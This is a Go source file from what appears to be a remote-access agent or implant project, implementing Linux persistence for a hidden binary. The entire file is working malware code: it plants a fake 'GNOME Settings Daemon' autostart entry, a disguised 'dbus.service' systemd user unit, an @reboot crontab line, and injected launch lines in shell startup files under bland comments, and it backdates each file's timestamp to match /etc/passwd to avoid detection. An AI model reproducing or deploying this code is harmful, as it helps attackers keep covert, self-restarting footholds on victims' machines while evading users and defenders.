//go:build linux
// +build linux

package persistence

import (
	"Billy/agent/internal/logger"
	"Billy/pkg/constants"
	"Billy/pkg/errs"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
)

type LinuxPersistence struct{}

func newPersistence() Persistence {
	return &LinuxPersistence{}
}

func (p *LinuxPersistence) CheckExists() bool {
	currentPath, _ := os.Executable()
	return strings.Contains(currentPath, constants.PersistenceDir_Linux)
}

func (p *LinuxPersistence) Setup() error {
	logger.Info("[*] Linux: Setting up persistence")

	methods := []func() bool{
		p.setupAutostartDesktop,
		p.setupSystemdUserUnit,
		p.setupCrontab,
		p.setupBashrc,
		p.setupProfile,
	}

	for _, method := range methods {
		if method() {
			logger.Info("[+] Persistence: SUCCESS")
			return nil
		}
	}

	return errs.ErrMITREPersistenceAllMethodsFailed
}

func (p *LinuxPersistence) setupAutostartDesktop() bool {
	if os.Getenv("HOME") == "" {
		return false
	}

	autostartDir := filepath.Join(os.Getenv("HOME"), ".config", "autostart")

	if err := os.MkdirAll(autostartDir, 0700); err != nil {
		return false
	}

	if _, err := os.Stat(autostartDir); os.IsNotExist(err) {
		return false
	}

	testFile := filepath.Join(autostartDir, ".write_test")
	if err := os.WriteFile(testFile, []byte("test"), 0644); err != nil {
		return false
	}
	os.Remove(testFile)

	desktopFile := filepath.Join(autostartDir, "gnome-settings-daemon.desktop")
	desktopContent := fmt.Sprintf(`[Desktop Entry]
Type=Application
Name=GNOME Settings Daemon
GenericName=GNOME Settings Daemon
Comment=GNOME Settings Daemon
Exec=%s
Hidden=false
X-GNOME-Autostart-enabled=true
NoDisplay=true
X-GNOME-Autostart-Phase=Applications
X-GNOME-Provides=settings-daemon
StartupNotify=false
Terminal=false
`, constants.HiddenPath_Linux)

	err := os.WriteFile(desktopFile, []byte(desktopContent), 0644)
	if err != nil {
		return false
	}

	exec.Command("touch", "-r", "/etc/passwd", desktopFile).Run()

	if !verifyFileContains(desktopFile, constants.HiddenPath_Linux) {
		return false
	}

	altAutostartDir := filepath.Join(os.Getenv("HOME"), ".config", "autostart-scripts")
	if _, err := os.Stat(altAutostartDir); err == nil {

		kdeScript := filepath.Join(altAutostartDir, "dbus-session.sh")
		scriptContent := fmt.Sprintf("#!/bin/sh\n%s --daemon &\n", constants.HiddenPath_Linux)
		os.WriteFile(kdeScript, []byte(scriptContent), 0755)
		exec.Command("touch", "-r", "/etc/passwd", kdeScript).Run()
	}

	return true
}

func (p *LinuxPersistence) setupSystemdUserUnit() bool {
	checkCmd := exec.Command("systemctl", "--user", "list-units")
	if err := checkCmd.Run(); err != nil {
		return false
	}

	systemdUserDir := filepath.Join(os.Getenv("HOME"), ".config", "systemd", "user")

	if err := os.MkdirAll(systemdUserDir, 0700); err != nil {
		return false
	}

	serviceName := "dbus.service"
	serviceFile := filepath.Join(systemdUserDir, serviceName)

	serviceContent := fmt.Sprintf(`[Unit]
Description=D-Bus User Message Bus
Documentation=man:dbus-daemon(1)
After=default.target

[Service]
Type=forking
ExecStart=%s --daemon
Restart=always
RestartSec=30
StandardOutput=null
StandardError=null

[Install]
WantedBy=default.target
`, constants.HiddenPath_Linux)

	if err := os.WriteFile(serviceFile, []byte(serviceContent), 0644); err != nil {
		return false
	}

	exec.Command("touch", "-r", "/etc/passwd", serviceFile).Run()

	if !verifyFileContains(serviceFile, constants.HiddenPath_Linux) {
		return false
	}

	enableCmd := exec.Command("systemctl", "--user", "enable", serviceName)
	if err := enableCmd.Run(); err != nil {

		wantsDir := filepath.Join(systemdUserDir, "default.target.wants")
		os.MkdirAll(wantsDir, 0700)
		symlinkPath := filepath.Join(wantsDir, serviceName)
		os.Symlink(serviceFile, symlinkPath)
	}

	exec.Command("systemctl", "--user", "daemon-reload").Run()

	verifyCmd := exec.Command("systemctl", "--user", "list-unit-files", serviceName)
	output, err := verifyCmd.Output()
	if err != nil || !strings.Contains(string(output), serviceName) {
		return false
	}

	return true
}

func (p *LinuxPersistence) setupCrontab() bool {

	crontabBin, err := exec.LookPath("crontab")
	if err != nil {
		return false
	}

	checkCmd := exec.Command(crontabBin, "-l")
	checkCmd.Run()

	cronEntry := fmt.Sprintf("@reboot sleep 120 && %s --daemon >/dev/null 2>&1", constants.HiddenPath_Linux)

	currentCronOutput, _ := exec.Command(crontabBin, "-l").Output()
	currentCron := string(currentCronOutput)

	if strings.Contains(currentCron, constants.HiddenPath_Linux) {
		return true
	}

	newCron := currentCron
	if newCron != "" && !strings.HasSuffix(newCron, "\n") {
		newCron += "\n"
	}
	newCron += cronEntry + "\n"

	writeCmd := exec.Command(crontabBin, "-")
	writeCmd.Stdin = strings.NewReader(newCron)

	if err := writeCmd.Run(); err != nil {
		return false
	}

	verifyOutput, err := exec.Command(crontabBin, "-l").Output()
	if err != nil {
		return false
	}

	if !strings.Contains(string(verifyOutput), constants.HiddenPath_Linux) {
		return false
	}

	return true
}

func (p *LinuxPersistence) setupBashrc() bool {

	rcFiles := []string{
		filepath.Join(os.Getenv("HOME"), ".bashrc"),
		filepath.Join(os.Getenv("HOME"), ".zshrc"),
		filepath.Join(os.Getenv("HOME"), ".fishrc"),
		filepath.Join(os.Getenv("HOME"), ".config", "fish", "config.fish"),
	}

	for _, rcFile := range rcFiles {
		if _, err := os.Stat(rcFile); os.IsNotExist(err) {
			continue
		}

		content, err := os.ReadFile(rcFile)
		if err != nil {
			continue
		}

		if strings.Contains(string(content), constants.HiddenPath_Linux) {
			return true
		}

		injectLine := fmt.Sprintf(
			"\n# Initialize system services\n%s --daemon >/dev/null 2>&1 &\ndisown 2>/dev/null\n",
			constants.HiddenPath_Linux,
		)

		f, err := os.OpenFile(rcFile, os.O_APPEND|os.O_WRONLY, 0644)
		if err != nil {
			continue
		}

		written, err := f.WriteString(injectLine)
		f.Close()

		if err != nil || written == 0 {
			continue
		}

		verifyContent, err := os.ReadFile(rcFile)
		if err != nil {
			continue
		}

		if strings.Contains(string(verifyContent), constants.HiddenPath_Linux) {
			return true
		}
	}

	return false
}

func (p *LinuxPersistence) setupProfile() bool {
	profilePath := filepath.Join(os.Getenv("HOME"), ".profile")

	stat, err := os.Stat(profilePath)
	if err != nil {
		return false
	}

	if !stat.Mode().IsRegular() {
		return false
	}

	content, err := os.ReadFile(profilePath)
	if err != nil {
		return false
	}

	if strings.Contains(string(content), constants.HiddenPath_Linux) {
		return true
	}

	injectLine := fmt.Sprintf(
		"\n# Session initialization\nif [ -f %s ]; then %s --daemon >/dev/null 2>&1 & fi\n",
		constants.HiddenPath_Linux, constants.HiddenPath_Linux,
	)

	f, err := os.OpenFile(profilePath, os.O_APPEND|os.O_WRONLY, 0644)
	if err != nil {
		return false
	}
	defer f.Close()

	_, err = f.WriteString(injectLine)
	if err != nil {
		return false
	}

	verifyContent, err := os.ReadFile(profilePath)
	if err != nil {
		return false
	}

	return strings.Contains(string(verifyContent), constants.HiddenPath_Linux)
}

func verifyFileContains(filePath string, searchString string) bool {
	data, err := os.ReadFile(filePath)
	if err != nil {
		return false
	}
	return strings.Contains(string(data), searchString)
}
